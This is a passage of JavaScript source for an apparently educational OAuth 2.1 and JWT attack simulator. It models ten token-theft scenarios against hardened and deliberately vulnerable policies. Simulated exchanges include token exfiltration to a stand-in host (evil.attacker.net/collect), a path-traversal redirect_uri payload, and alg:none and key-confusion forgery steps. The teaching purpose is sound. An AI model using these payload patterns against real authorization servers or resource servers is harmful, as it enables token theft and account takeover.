(function (root) {
  "use strict";

  const TL = (root.TokenLab = root.TokenLab || {});
  const C = TL.Crypto;
  if (!C) {
    const err = new Error("protocol.js requires crypto.js to be loaded first (window.TokenLab.Crypto missing).");
    err.code = "ERR_CRYPTO_NOT_LOADED";
    throw err;
  }

  function fail(code, message) {
    const err = new TypeError(message);
    err.code = code;
    throw err;
  }

  function assertKeys(keys, fnName) {
    if (!keys || !keys.asKey || !keys.clientDpop || !keys.attackerDpop) {
      fail(
        "ERR_MISSING_KEYS",
        `${fnName} requires keys = { asKey, clientDpop, attackerDpop }. Generate via TokenLab.Crypto.`
      );
    }
  }

  const ORIGINS = {
    CLIENT_SPA: "https://client.app",
    AUTH_SERVER: "https://auth.idp.internal",
    RESOURCE_SERVER: "https://api.resource.internal",
    ATTACKER_PROXY: "https://evil.attacker.net",
    ROGUE_IDP: "https://evil-idp.attacker.net"
  };

  const REGISTERED_REDIRECT_URI = "https://client.app/callback";
  const CLIENT_ID = "massie-web-client";
  const AUDIENCE = ORIGINS.RESOURCE_SERVER;
  const VAULT_URL = ORIGINS.RESOURCE_SERVER + "/api/vault";
  const VAULT_SECRET = {
    account: "vault-prod-01",
    balanceUsd: 1482900,
    apiKeyPreview: "sk_live_98f3...a421",
    classification: "CONFIDENTIAL"
  };

  const HARDENED_POLICY = {
    pkceMode: "S256",
    allowImplicitGrant: false,
    strictRedirectUri: true,
    enforceStateCsrf: true,
    jwtVerifyMode: "STRICT_RS256",
    enforceIssValidation: true,
    requireDpopBinding: true,
    rotateRefreshTokens: true,
    pinJwksUri: true
  };

  const VULNERABLE_POLICY = {
    pkceMode: "DISABLED",
    allowImplicitGrant: true,
    strictRedirectUri: false,
    enforceStateCsrf: false,
    jwtVerifyMode: "VULNERABLE_DYNAMIC_ALG",
    enforceIssValidation: false,
    requireDpopBinding: false,
    rotateRefreshTokens: false,
    pinJwksUri: false
  };

  const CONTROLS = [
    {
      key: "pkceMode",
      label: "Require PKCE Code Proof (S256)",
      rfc: "RFC 7636 · OAuth 2.1",
      tooltip: "Ties the login code to a SHA-256 secret held only by the app, stopping stolen-code theft.",
      type: "pkce",
      hardenedValue: "S256",
      isHardened: (p) => p.pkceMode === "S256"
    },
    {
      key: "allowImplicitGrant",
      label: "Block Legacy Implicit Flow",
      rfc: "OAuth 2.1 · No #token",
      tooltip: "Prevents access tokens from appearing directly in browser URL fragments where scripts can steal them.",
      type: "bool",
      hardenedValue: false,
      isHardened: (p) => p.allowImplicitGrant === false
    },
    {
      key: "strictRedirectUri",
      label: "Exact Callback URL Match",
      rfc: "RFC 9700 §2.1",
      tooltip: "Rejects sneaky ../ paths or extra parameters that bounce login codes to attacker sites.",
      type: "bool",
      hardenedValue: true,
      isHardened: (p) => p.strictRedirectUri === true
    },
    {
      key: "enforceStateCsrf",
      label: "Verify state CSRF Token",
      rfc: "RFC 9700 §2.1",
      tooltip: "Ensures the login callback belongs to the same browser session that started sign-in.",
      type: "bool",
      hardenedValue: true,
      isHardened: (p) => p.enforceStateCsrf === true
    },
    {
      key: "jwtVerifyMode",
      label: "Pin RS256 JWT Algorithm",
      rfc: "No alg:none / HS256",
      tooltip: "Stops attackers from stripping signatures or forging HMAC tokens with the server's public key.",
      type: "bool",
      hardenedValue: "STRICT_RS256",
      isHardened: (p) => p.jwtVerifyMode === "STRICT_RS256"
    },
    {
      key: "enforceIssValidation",
      label: "Verify Issuer (iss) Parameter",
      rfc: "RFC 9207 Mix-Up",
      tooltip: "Confirms which identity provider sent the code so it is never mailed to a rogue server.",
      type: "bool",
      hardenedValue: true,
      isHardened: (p) => p.enforceIssValidation === true
    },
    {
      key: "requireDpopBinding",
      label: "Bind Tokens to Client Key (DPoP)",
      rfc: "RFC 9449 · ES256 cnf.jkt",
      tooltip: "Locks tokens to this client's ECDSA P-256 key so stolen bearer tokens fail elsewhere.",
      type: "bool",
      hardenedValue: true,
      isHardened: (p) => p.requireDpopBinding === true
    },
    {
      key: "rotateRefreshTokens",
      label: "Rotate Refresh Tokens (Reuse Detection)",
      rfc: "RFC 9700 §4.14.2",
      tooltip: "Issues a new refresh token on each use and revokes the entire token family if a prior one is replayed.",
      type: "bool",
      hardenedValue: true,
      isHardened: (p) => p.rotateRefreshTokens === true
    },
    {
      key: "pinJwksUri",
      label: "Pin Trusted JWKS URI (Block jku)",
      rfc: "RFC 8725 §3.10",
      tooltip: "Ignores untrusted jku URLs inside JWT headers so Resource Servers never fetch attacker signing keys.",
      type: "bool",
      hardenedValue: true,
      isHardened: (p) => p.pinJwksUri === true
    }
  ];

  const SCENARIOS = [
    {
      id: "pkce_intercept",
      num: 1,
      group: "oauth",
      title: "Authorization Code Interception",
      shortDesc: "Steal ?code= from redirect before Client exchanges it.",
      whyMatters: "Without S256 PKCE, any malware or extension reading callback URLs can race the Client to /token and obtain full access.",
      controlKey: "pkceMode",
      rfc: "RFC 7636 / RFC 9700 §2.1",
      isDefended: (p) => p.pkceMode === "S256"
    },
    {
      id: "implicit_leak",
      num: 2,
      group: "oauth",
      title: "Legacy Implicit Grant Leak",
      shortDesc: "Request response_type=token and exfiltrate #access_token.",
      whyMatters: "Implicit flow exposes raw bearer tokens in browser history, Referer headers, and DOM XSS sinks. OAuth 2.1 removes it.",
      controlKey: "allowImplicitGrant",
      rfc: "OAuth 2.1 §2.1 / RFC 9700",
      isDefended: (p) => p.allowImplicitGrant === false
    },
    {
      id: "open_redirect",
      num: 3,
      group: "oauth",
      title: "Loose redirect_uri Exfiltration",
      shortDesc: "Inject /callback/../../redirect?to=evil.attacker.net.",
      whyMatters: "Prefix matching lets path traversal bounce authorization codes off a trusted domain straight to an attacker origin.",
      controlKey: "strictRedirectUri",
      rfc: "RFC 9700 §2.1 / §4.1",
      isDefended: (p) => p.strictRedirectUri === true
    },
    {
      id: "csrf_state",
      num: 4,
      group: "oauth",
      title: "CSRF Account Binding (No state)",
      shortDesc: "Force victim browser to load attacker's state-less callback.",
      whyMatters: "Missing state binding lets an attacker link their own account to the victim's session and harvest saved data.",
      controlKey: "enforceStateCsrf",
      rfc: "RFC 9700 §2.1 / §4.7",
      isDefended: (p) => p.enforceStateCsrf === true
    },
    {
      id: "jwt_alg_none",
      num: 5,
      group: "token",
      title: "JWT alg: \"none\" Stripping",
      shortDesc: "Forge admin_01 payload with alg:\"none\" and empty signature.",
      whyMatters: "Resource servers trusting unauthenticated JWT headers accept forged unsigned tokens as valid admin credentials.",
      controlKey: "jwtVerifyMode",
      rfc: "RFC 8725 §3.1",
      isDefended: (p) => p.jwtVerifyMode === "STRICT_RS256"
    },
    {
      id: "jwt_key_confusion",
      num: 6,
      group: "token",
      title: "RS256-to-HS256 Key Confusion",
      shortDesc: "Sign forged HS256 JWT using AS's public SPKI PEM key.",
      whyMatters: "Dynamic algorithm routing feeds the server's public RSA PEM into HMAC verification—allowing anyone with JWKS to forge tokens.",
      controlKey: "jwtVerifyMode",
      rfc: "RFC 8725 §3.1 / §3.2",
      isDefended: (p) => p.jwtVerifyMode === "STRICT_RS256"
    },
    {
      id: "idp_mixup",
      num: 7,
      group: "oauth",
      title: "IdP Mix-Up (Missing iss)",
      shortDesc: "Trick Client into mailing valid AS code to evil-idp.",
      whyMatters: "Multi-IdP clients without RFC 9207 iss verification cannot tell which server issued a callback code, leaking it to a rogue IdP.",
      controlKey: "enforceIssValidation",
      rfc: "RFC 9207 / RFC 9700 §4.4",
      isDefended: (p) => p.enforceIssValidation === true
    },
    {
      id: "dpop_replay",
      num: 8,
      group: "token",
      title: "Stolen Bearer Replay vs. DPoP",
      shortDesc: "Replay stolen access_token from evil.attacker.net.",
      whyMatters: "Bearer tokens work for anyone holding the string. DPoP binds tokens to the Client's private P-256 key thumbprint (cnf.jkt).",
      controlKey: "requireDpopBinding",
      rfc: "RFC 9449 / OAuth 2.1",
      isDefended: (p) => p.requireDpopBinding === true
    },
    {
      id: "refresh_replay",
      num: 9,
      group: "oauth",
      title: "Refresh Token Replay & Rotation",
      shortDesc: "Replay rotated refresh_token after Client exchanges it.",
      whyMatters: "Static refresh tokens let thieves mint access tokens silently forever. Rotation with reuse detection revokes the entire session family.",
      controlKey: "rotateRefreshTokens",
      rfc: "RFC 9700 §4.14.2 / OAuth 2.1",
      isDefended: (p) => p.rotateRefreshTokens === true
    },
    {
      id: "jwt_jku_spoof",
      num: 10,
      group: "token",
      title: "JWT jku Header Spoofing",
      shortDesc: "Point header.jku at evil.attacker.net/.well-known/jwks.json.",
      whyMatters: "Resource servers that fetch JWKS URLs directly from untrusted JWT headers let attackers sign forged RS256 admin tokens with their own keypair.",
      controlKey: "pinJwksUri",
      rfc: "RFC 8725 §3.10",
      isDefended: (p) => p.pinJwksUri === true
    }
  ];

  const VALID_SCENARIO_IDS = new Set(["oauth_baseline", ...SCENARIOS.map((s) => s.id)]);

  /** Evaluate the 9 security switches and return `{ score, total, status, checks }`. */
  function computeCompliance(policy) {
    const checks = CONTROLS.map((ctrl) => ({
      key: ctrl.key,
      label: ctrl.label,
      rfc: ctrl.rfc,
      passed: ctrl.isHardened(policy)
    }));
    const score = checks.filter((c) => c.passed).length;
    const status = score === checks.length ? "HARDENED" : score >= 4 ? "PARTIAL" : "VULNERABLE";
    return { score, total: checks.length, status, checks };
  }

  function nowTimestamp() {
    const d = new Date();
    const p = (n, len = 2) => String(n).padStart(len, "0");
    return `${p(d.getHours())}:${p(d.getMinutes())}:${p(d.getSeconds())}.${p(d.getMilliseconds(), 3)}`;
  }

  function nextExchangeId(session) {
    session.seq += 1;
    return "http_" + String(session.seq).padStart(3, "0");
  }

  function recordExchange(session, exchange) {
    const item = {
      id: nextExchangeId(session),
      timestamp: nowTimestamp(),
      ...exchange
    };
    session.exchanges.push(item);
    return item;
  }

  /**
   * Issue a signed RS256 access token from the virtual Authorization Server.
   * @param {object} keys - `{ asKey, clientDpop, attackerDpop }`.
   * @param {object} [opts] - `{ sub="user_42", scope="profile:read vault:read", dpopJkt=null, ttlSec=300 }`.
   */
  async function issueAccessToken(keys, opts = {}) {
    if (!keys || !keys.asKey) {
      fail("ERR_MISSING_KEYS", "issueAccessToken(keys, opts) requires keys.asKey.");
    }
    const {
      sub = "user_42",
      scope = "profile:read vault:read",
      dpopJkt = null,
      ttlSec = 300
    } = opts;
    const now = Math.floor(Date.now() / 1000);
    const header = { alg: "RS256", typ: "JWT", kid: keys.asKey.kid };
    const payload = {
      iss: ORIGINS.AUTH_SERVER,
      sub,
      aud: AUDIENCE,
      client_id: CLIENT_ID,
      scope,
      iat: now,
      exp: now + ttlSec,
      jti: C.randomB64Url(10)
    };
    if (dpopJkt) {
      payload.cnf = { jkt: dpopJkt };
    }
    return C.signJwtRs256(header, payload, keys.asKey);
  }

  /**
   * Test an access token against the virtual Resource Server `GET /api/vault`.
   * @param {string} token
   * @param {object} [policy] - Defaults to `HARDENED_POLICY`.
   * @param {object} keys
   * @param {object} [opts] - `{ dpopProof?, asAttacker=false, ignoreExp=false }`.
   */
  async function probeVault(token, policy = HARDENED_POLICY, keys, opts = {}) {
    assertKeys(keys, "probeVault(token, policy, keys, opts)");
    const { dpopProof = null, asAttacker = false, ignoreExp = false } = opts;

    let verifyKey = keys.asKey;
    const preParsed = C.parseJwt(token);
    if (preParsed.ok && preParsed.header.jku) {
      const trustedJku = String(preParsed.header.jku).startsWith(ORIGINS.AUTH_SERVER + "/");
      if (!trustedJku) {
        if (policy.pinJwksUri !== false) {
          return {
            status: 401,
            statusText: "Unauthorized",
            verification: {
              ok: false,
              parsedOk: true,
              code: "ERR_UNTRUSTED_JKU",
              sigValid: false,
              sigStatus: "INVALID",
              sigReason: `Untrusted jku header (${preParsed.header.jku}) rejected; JWKS URI is pinned to ${ORIGINS.AUTH_SERVER}.`
            },
            body: {
              error: "invalid_token",
              error_description: "Untrusted jku header rejected; JWKS URI is pinned to auth.idp.internal."
            }
          };
        }
        if (keys.attackerAsKey) {
          verifyKey = keys.attackerAsKey;
        }
      }
    }

    const verification = await C.verifyJwt(token, {
      asKey: verifyKey,
      jwtVerifyMode: policy.jwtVerifyMode,
      expectedIss: ORIGINS.AUTH_SERVER,
      expectedAud: AUDIENCE,
      ignoreExp
    });

    if (!verification.parsedOk || !verification.sigValid) {
      return {
        status: 401,
        statusText: "Unauthorized",
        verification,
        body: { error: "invalid_token", error_description: verification.sigReason }
      };
    }

    if (!verification.claimsValid) {
      return {
        status: 401,
        statusText: "Unauthorized",
        verification,
        body: { error: "invalid_token", error_description: verification.claimsErrors.join(" ") }
      };
    }

    if (policy.requireDpopBinding) {
      const boundJkt = verification.payload.cnf && verification.payload.cnf.jkt;
      if (!boundJkt) {
        return {
          status: 401,
          statusText: "Unauthorized",
          verification,
          body: {
            error: "invalid_dpop_proof",
            error_description: "Token lacks sender-constrained cnf.jkt claim required by DPoP policy."
          }
        };
      }
      const ath = await C.sha256B64Url(token);
      let proof = dpopProof;
      if (!proof) {
        const signer = asAttacker ? keys.attackerDpop : keys.clientDpop;
        proof = await C.createDpopProof(signer, { htm: "GET", htu: VAULT_URL, ath });
      }
      const dpopCheck = await C.verifyDpopProof(proof, {
        htm: "GET",
        htu: VAULT_URL,
        ath,
        expectedJkt: boundJkt
      });
      if (!dpopCheck.ok) {
        return {
          status: 401,
          statusText: "Unauthorized",
          verification,
          dpopCheck,
          body: { error: "invalid_dpop_proof", error_description: dpopCheck.reason }
        };
      }
    }

    return {
      status: 200,
      statusText: "OK",
      verification,
      body: {
        status: "ACCESS_GRANTED",
        subject: verification.payload.sub,
        scope: verification.payload.scope,
        vault: VAULT_SECRET
      }
    };
  }

  /**
   * Create a new deterministic protocol session for a scenario (or `null` for baseline OAuth 2.1).
   * @param {string|null} [scenarioId]
   * @param {object} [policy]
   * @param {object} keys
   */
  function createFlowSession(scenarioId = null, policy = HARDENED_POLICY, keys) {
    assertKeys(keys, "createFlowSession(scenarioId, policy, keys)");
    if (scenarioId !== null && scenarioId !== undefined && !VALID_SCENARIO_IDS.has(scenarioId)) {
      fail(
        "ERR_UNKNOWN_SCENARIO",
        `Unknown scenarioId ${JSON.stringify(scenarioId)}. Valid IDs: ${Array.from(VALID_SCENARIO_IDS).join(", ")}.`
      );
    }
    const scenario = SCENARIOS.find((s) => s.id === scenarioId) || null;
    return {
      scenarioId: scenario ? scenario.id : "oauth_baseline",
      scenario,
      policy: { ...policy },
      keys,
      step: 0,
      done: false,
      seq: 0,
      exchanges: [],
      pkce: null,
      stateToken: C.randomB64Url(12),
      authCodes: {},
      refreshFamilies: {},
      activeCode: null,
      activeJwt: "",
      outcome: null,
      scratch: {}
    };
  }

  function setBlocked(session, { httpStatus, actor, summary, rfcRef }) {
    session.done = true;
    session.outcome = {
      status: "BLOCKED",
      httpStatus,
      actor,
      summary,
      vulnerableControl: session.scenario ? session.scenario.controlKey : null,
      rfcRef: rfcRef || (session.scenario ? session.scenario.rfc : "RFC 9700"),
      data: null
    };
  }

  function setBreached(session, { httpStatus = 200, actor, summary, data, rfcRef }) {
    session.done = true;
    session.outcome = {
      status: "BREACHED",
      httpStatus,
      actor,
      summary,
      vulnerableControl: session.scenario ? session.scenario.controlKey : null,
      rfcRef: rfcRef || (session.scenario ? session.scenario.rfc : "RFC 9700"),
      data
    };
  }

  function createAuthorizationCode(session, { codeChallenge = null, codeChallengeMethod = null, redirectUri = REGISTERED_REDIRECT_URI }) {
    const code = "ac_" + C.randomB64Url(8);
    session.authCodes[code] = {
      code,
      clientId: CLIENT_ID,
      redirectUri,
      codeChallenge,
      codeChallengeMethod,
      used: false
    };
    session.activeCode = code;
    return code;
  }

  function redeemAuthorizationCode(session, { code, clientId, redirectUri }) {
    const rec = session.authCodes[code];
    if (!rec) {
      return { ok: false, error: "invalid_grant", desc: "Unknown authorization code." };
    }
    if (rec.used) {
      return { ok: false, error: "invalid_grant", desc: "Authorization code already redeemed (single-use violation)." };
    }
    if (rec.clientId !== clientId || rec.redirectUri !== redirectUri) {
      return { ok: false, error: "invalid_grant", desc: "client_id or redirect_uri does not match code grant binding." };
    }
    if (rec.codeChallenge) {
      return { ok: true, rec, needsPkceCheck: true };
    }
    rec.used = true;
    return { ok: true, rec, needsPkceCheck: false };
  }

  async function finalizeTokenExchange(session, { code, redirectUri, codeVerifier, dpopKey }) {
    const redeemed = redeemAuthorizationCode(session, { code, clientId: CLIENT_ID, redirectUri });
    if (!redeemed.ok) {
      return { ok: false, status: 400, body: { error: redeemed.error, error_description: redeemed.desc } };
    }
    if (redeemed.needsPkceCheck) {
      const pkceOk = await C.verifyPkce(codeVerifier, redeemed.rec.codeChallenge, redeemed.rec.codeChallengeMethod);
      if (!pkceOk) {
        return {
          ok: false,
          status: 400,
          body: {
            error: "invalid_grant",
            error_description: `PKCE ${redeemed.rec.codeChallengeMethod} verification failed (code_verifier mismatch).`
          }
        };
      }
      redeemed.rec.used = true;
    }

    const dpopJkt = session.policy.requireDpopBinding && dpopKey ? dpopKey.jkt : null;
    const accessToken = await issueAccessToken(session.keys, { dpopJkt });
    session.activeJwt = accessToken;

    let dpopProof = null;
    if (dpopJkt && dpopKey) {
      dpopProof = await C.createDpopProof(dpopKey, {
        htm: "POST",
        htu: ORIGINS.AUTH_SERVER + "/token"
      });
    }

    return {
      ok: true,
      status: 200,
      dpopProof,
      body: {
        access_token: accessToken,
        token_type: dpopJkt ? "DPoP" : "Bearer",
        expires_in: 300,
        scope: "profile:read vault:read"
      }
    };
  }

  async function callVaultWithTrace(session, {
    step,
    actorFrom,
    signer = null,
    interceptedByAttacker = false,
    policyOverride = null,
    kindOverride = null,
    extraResponseFields = null
  }) {
    const effectivePolicy = policyOverride || session.policy;
    let dpopProof = null;
    if (effectivePolicy.requireDpopBinding && signer) {
      const ath = await C.sha256B64Url(session.activeJwt);
      dpopProof = await C.createDpopProof(signer, { htm: "GET", htu: VAULT_URL, ath });
    }
    const res = await probeVault(session.activeJwt, effectivePolicy, session.keys, { dpopProof });
    const scheme = effectivePolicy.requireDpopBinding ? "DPoP" : "Bearer";
    recordExchange(session, {
      step,
      actorFrom,
      actorTo: "RESOURCE_SERVER",
      interceptedByAttacker,
      kind: kindOverride || (res.status === 200 ? (interceptedByAttacker ? "breach" : "legit") : "blocked"),
      request: {
        method: "GET",
        url: VAULT_URL,
        headers: {
          Authorization: `${scheme} ${session.activeJwt}`,
          ...(dpopProof ? { DPoP: dpopProof } : {})
        }
      },
      response: {
        status: res.status,
        statusText: res.statusText,
        body: extraResponseFields ? { ...res.body, ...extraResponseFields } : res.body
      }
    });
    return res;
  }

  /** Advance `session` by one deterministic step (`1..4`). */
  async function advanceStep(session) {
    if (session.done) return session;
    session.step += 1;
    const id = session.scenarioId;

    if (id === "pkce_intercept" || id === "oauth_baseline") {
      return stepPkceOrBaseline(session, id === "pkce_intercept");
    }
    if (id === "implicit_leak") return stepImplicitLeak(session);
    if (id === "open_redirect") return stepOpenRedirect(session);
    if (id === "csrf_state") return stepCsrfState(session);
    if (id === "jwt_alg_none" || id === "jwt_key_confusion") {
      return stepJwtForgery(session, id === "jwt_key_confusion");
    }
    if (id === "idp_mixup") return stepIdpMixup(session);
    if (id === "dpop_replay") return stepDpopReplay(session);
    if (id === "refresh_replay") return stepRefreshReplay(session);
    if (id === "jwt_jku_spoof") return stepJwtJkuSpoof(session);

    session.done = true;
    return session;
  }

  async function stepPkceOrBaseline(session, isAttack) {
    const p = session.policy;
    if (session.step === 1) {
      session.pkce = await C.generatePkce(p.pkceMode);
      const query = {
        response_type: "code",
        client_id: CLIENT_ID,
        redirect_uri: REGISTERED_REDIRECT_URI,
        scope: "profile:read vault:read",
        state: session.stateToken
      };
      if (session.pkce) {
        query.code_challenge = session.pkce.codeChallenge;
        query.code_challenge_method = session.pkce.method;
      }
      recordExchange(session, {
        step: 1,
        actorFrom: "CLIENT_SPA",
        actorTo: "AUTH_SERVER",
        interceptedByAttacker: false,
        kind: "legit",
        request: { method: "GET", url: ORIGINS.AUTH_SERVER + "/authorize", query },
        response: { status: 200, statusText: "Consent Granted", body: { user: "user_42" } }
      });
      return session;
    }

    if (session.step === 2) {
      const code = createAuthorizationCode(session, {
        codeChallenge: session.pkce ? session.pkce.codeChallenge : null,
        codeChallengeMethod: session.pkce ? session.pkce.method : null
      });
      const location = `${REGISTERED_REDIRECT_URI}?code=${code}&state=${session.stateToken}` +
        (p.enforceIssValidation ? `&iss=${encodeURIComponent(ORIGINS.AUTH_SERVER)}` : "");
      recordExchange(session, {
        step: 2,
        actorFrom: "AUTH_SERVER",
        actorTo: isAttack ? "ATTACKER_PROXY" : "CLIENT_SPA",
        interceptedByAttacker: isAttack,
        kind: isAttack ? "intercept" : "legit",
        request: { method: "GET", url: ORIGINS.AUTH_SERVER + "/authorize/callback" },
        response: {
          status: 302,
          statusText: "Found",
          headers: { Location: location },
          body: { intercepted: isAttack, stolenCode: isAttack ? code : undefined }
        }
      });
      return session;
    }

    if (session.step === 3) {
      const actor = isAttack ? "ATTACKER_PROXY" : "CLIENT_SPA";
      const attackerVerifier = p.pkceMode === "plain" && session.pkce
        ? session.pkce.codeChallenge
        : (p.pkceMode === "S256" ? "attacker_guessed_verifier_invalid" : undefined);
      const codeVerifier = isAttack ? attackerVerifier : (session.pkce ? session.pkce.codeVerifier : undefined);

      const ex = await finalizeTokenExchange(session, {
        code: session.activeCode,
        redirectUri: REGISTERED_REDIRECT_URI,
        codeVerifier,
        dpopKey: isAttack ? session.keys.attackerDpop : session.keys.clientDpop
      });
      recordExchange(session, {
        step: 3,
        actorFrom: actor,
        actorTo: "AUTH_SERVER",
        interceptedByAttacker: isAttack,
        kind: ex.ok ? (isAttack ? "breach" : "legit") : "blocked",
        request: {
          method: "POST",
          url: ORIGINS.AUTH_SERVER + "/token",
          headers: {
            "Content-Type": "application/x-www-form-urlencoded",
            ...(ex.dpopProof ? { DPoP: ex.dpopProof } : {})
          },
          body: {
            grant_type: "authorization_code",
            client_id: CLIENT_ID,
            code: session.activeCode,
            redirect_uri: REGISTERED_REDIRECT_URI,
            ...(codeVerifier !== undefined ? { code_verifier: codeVerifier } : {})
          }
        },
        response: { status: ex.status, statusText: ex.ok ? "OK" : "Bad Request", body: ex.body }
      });

      if (!ex.ok) {
        setBlocked(session, {
          httpStatus: ex.status,
          actor: "AUTH_SERVER",
          summary: "AS rejected stolen code at /token because Attacker cannot invert the SHA-256 PKCE code_challenge."
        });
      }
      return session;
    }

    if (session.step === 4) {
      const actor = isAttack ? "ATTACKER_PROXY" : "CLIENT_SPA";
      const signer = isAttack ? session.keys.attackerDpop : session.keys.clientDpop;
      const res = await callVaultWithTrace(session, {
        step: 4,
        actorFrom: actor,
        signer,
        interceptedByAttacker: isAttack
      });

      if (!isAttack && res.status === 200) {
        session.done = true;
        session.outcome = {
          status: "AUTHORIZED",
          httpStatus: 200,
          actor: "RESOURCE_SERVER",
          summary: "Clean OAuth 2.1 + PKCE S256 login completed with zero interception.",
          vulnerableControl: null,
          rfcRef: "OAuth 2.1 / RFC 9700",
          data: res.body
        };
      } else if (res.status === 200) {
        const modeNote = p.pkceMode === "plain"
          ? "PKCE 'plain' exposes code_verifier directly in the intercepted authorization request."
          : "PKCE is disabled, letting Attacker exchange the intercepted ?code= for an access_token.";
        setBreached(session, {
          httpStatus: 200,
          actor: "AUTH_SERVER",
          summary: modeNote + " Attacker read /api/vault.",
          data: res.body
        });
      } else {
        setBlocked(session, {
          httpStatus: res.status,
          actor: "RESOURCE_SERVER",
          summary: res.body.error_description
        });
      }
      return session;
    }
    return session;
  }

  async function stepImplicitLeak(session) {
    const p = session.policy;
    if (session.step === 1) {
      recordExchange(session, {
        step: 1,
        actorFrom: "CLIENT_SPA",
        actorTo: "AUTH_SERVER",
        interceptedByAttacker: false,
        kind: "legit",
        request: {
          method: "GET",
          url: ORIGINS.AUTH_SERVER + "/authorize",
          query: {
            response_type: "token",
            client_id: CLIENT_ID,
            redirect_uri: REGISTERED_REDIRECT_URI,
            scope: "profile:read vault:read",
            state: session.stateToken
          }
        },
        response: p.allowImplicitGrant
          ? { status: 200, statusText: "Consent Granted (Legacy Implicit)", body: { warning: "Token will appear in URL #fragment" } }
          : {
              status: 400,
              statusText: "Bad Request",
              body: { error: "unsupported_response_type", error_description: "OAuth 2.1 prohibits Implicit grant (response_type=token)." }
            }
      });
      if (!p.allowImplicitGrant) {
        setBlocked(session, {
          httpStatus: 400,
          actor: "AUTH_SERVER",
          summary: "AS rejected response_type=token at /authorize per OAuth 2.1 deprecation of Implicit flow."
        });
      }
      return session;
    }

    if (session.step === 2) {
      const token = await issueAccessToken(session.keys);
      session.activeJwt = token;
      recordExchange(session, {
        step: 2,
        actorFrom: "AUTH_SERVER",
        actorTo: "CLIENT_SPA",
        interceptedByAttacker: true,
        kind: "intercept",
        request: { method: "GET", url: ORIGINS.AUTH_SERVER + "/authorize/callback" },
        response: {
          status: 302,
          statusText: "Found",
          headers: { Location: `${REGISTERED_REDIRECT_URI}#access_token=${token}&token_type=Bearer&expires_in=300` }
        }
      });
      return session;
    }

    if (session.step === 3) {
      recordExchange(session, {
        step: 3,
        actorFrom: "CLIENT_SPA",
        actorTo: "ATTACKER_PROXY",
        interceptedByAttacker: true,
        kind: "intercept",
        request: {
          method: "POST",
          url: ORIGINS.ATTACKER_PROXY + "/collect",
          body: { source: "location.hash XSS / Referer leak", exfiltrated_access_token: session.activeJwt }
        },
        response: { status: 204, statusText: "No Content", body: { captured: true } }
      });
      return session;
    }

    if (session.step === 4) {
      // Legacy Implicit grants skip /token and issue plain Bearer tokens without DPoP binding.
      const res = await callVaultWithTrace(session, {
        step: 4,
        actorFrom: "ATTACKER_PROXY",
        interceptedByAttacker: true,
        policyOverride: { ...p, requireDpopBinding: false }
      });
      if (res.status === 200) {
        setBreached(session, {
          httpStatus: 200,
          actor: "AUTH_SERVER",
          summary: "Implicit flow leaked raw access_token in URL #fragment; Attacker harvested and replayed it against /api/vault.",
          data: res.body
        });
      } else {
        setBlocked(session, { httpStatus: res.status, actor: "RESOURCE_SERVER", summary: res.body.error_description });
      }
      return session;
    }
    return session;
  }

  async function stepOpenRedirect(session) {
    const p = session.policy;
    const rawEvilRedirect = `${REGISTERED_REDIRECT_URI}/../../redirect?to=${ORIGINS.ATTACKER_PROXY}/steal`;

    if (session.step === 1) {
      // Compare raw unnormalized string strictly when hardened; URL() collapses `..` automatically.
      const accepted = p.strictRedirectUri
        ? rawEvilRedirect === REGISTERED_REDIRECT_URI
        : rawEvilRedirect.startsWith(REGISTERED_REDIRECT_URI);

      recordExchange(session, {
        step: 1,
        actorFrom: "ATTACKER_PROXY",
        actorTo: "AUTH_SERVER",
        interceptedByAttacker: true,
        kind: accepted ? "intercept" : "blocked",
        request: {
          method: "GET",
          url: ORIGINS.AUTH_SERVER + "/authorize",
          query: {
            response_type: "code",
            client_id: CLIENT_ID,
            redirect_uri: rawEvilRedirect,
            state: session.stateToken
          }
        },
        response: accepted
          ? { status: 200, statusText: "Prefix Check Passed (Loose Match)", body: { acceptedRedirectUri: rawEvilRedirect } }
          : {
              status: 400,
              statusText: "Bad Request",
              body: {
                error: "invalid_request",
                error_description: "Raw unnormalized redirect_uri does not strictly equal registered callback."
              }
            }
      });

      if (!accepted) {
        setBlocked(session, {
          httpStatus: 400,
          actor: "AUTH_SERVER",
          summary: "AS compared raw unnormalized redirect_uri bytes and rejected path-traversal open redirector."
        });
      }
      return session;
    }

    if (session.step === 2) {
      const code = createAuthorizationCode(session, { redirectUri: rawEvilRedirect });
      session.scratch.redirectUriUsed = rawEvilRedirect;
      recordExchange(session, {
        step: 2,
        actorFrom: "AUTH_SERVER",
        actorTo: "CLIENT_SPA",
        interceptedByAttacker: true,
        kind: "intercept",
        request: { method: "GET", url: ORIGINS.AUTH_SERVER + "/authorize/callback" },
        response: {
          status: 302,
          statusText: "Found",
          headers: { Location: `${rawEvilRedirect}&code=${code}` }
        }
      });
      return session;
    }

    if (session.step === 3) {
      const bouncedUrl = `${ORIGINS.ATTACKER_PROXY}/steal?code=${session.activeCode}`;
      recordExchange(session, {
        step: 3,
        actorFrom: "CLIENT_SPA",
        actorTo: "ATTACKER_PROXY",
        interceptedByAttacker: true,
        kind: "intercept",
        request: {
          method: "GET",
          url: "https://client.app/redirect?to=" + ORIGINS.ATTACKER_PROXY + "/steal",
          body: { note: "Path /callback/../../redirect normalized to open redirector, bouncing ?code= to Attacker" }
        },
        response: { status: 302, statusText: "Found", headers: { Location: bouncedUrl } }
      });
      return session;
    }

    if (session.step === 4) {
      const ex = await finalizeTokenExchange(session, {
        code: session.activeCode,
        redirectUri: session.scratch.redirectUriUsed,
        dpopKey: session.keys.attackerDpop
      });
      if (!ex.ok) {
        recordExchange(session, {
          step: 4,
          actorFrom: "ATTACKER_PROXY",
          actorTo: "AUTH_SERVER",
          interceptedByAttacker: true,
          kind: "blocked",
          request: { method: "POST", url: ORIGINS.AUTH_SERVER + "/token", body: { code: session.activeCode } },
          response: { status: ex.status, statusText: "Bad Request", body: ex.body }
        });
        setBlocked(session, { httpStatus: ex.status, actor: "AUTH_SERVER", summary: ex.body.error_description });
        return session;
      }
      const res = await callVaultWithTrace(session, {
        step: 4,
        actorFrom: "ATTACKER_PROXY",
        signer: session.keys.attackerDpop,
        interceptedByAttacker: true
      });
      if (res.status === 200) {
        setBreached(session, {
          httpStatus: 200,
          actor: "AUTH_SERVER",
          summary: "Loose prefix check allowed path traversal (/callback/../../redirect) to bounce ?code= to evil.attacker.net.",
          data: res.body
        });
      } else {
        setBlocked(session, { httpStatus: res.status, actor: "RESOURCE_SERVER", summary: res.body.error_description });
      }
      return session;
    }
    return session;
  }

  async function stepCsrfState(session) {
    const p = session.policy;
    if (session.step === 1) {
      session.pkce = await C.generatePkce(p.pkceMode);
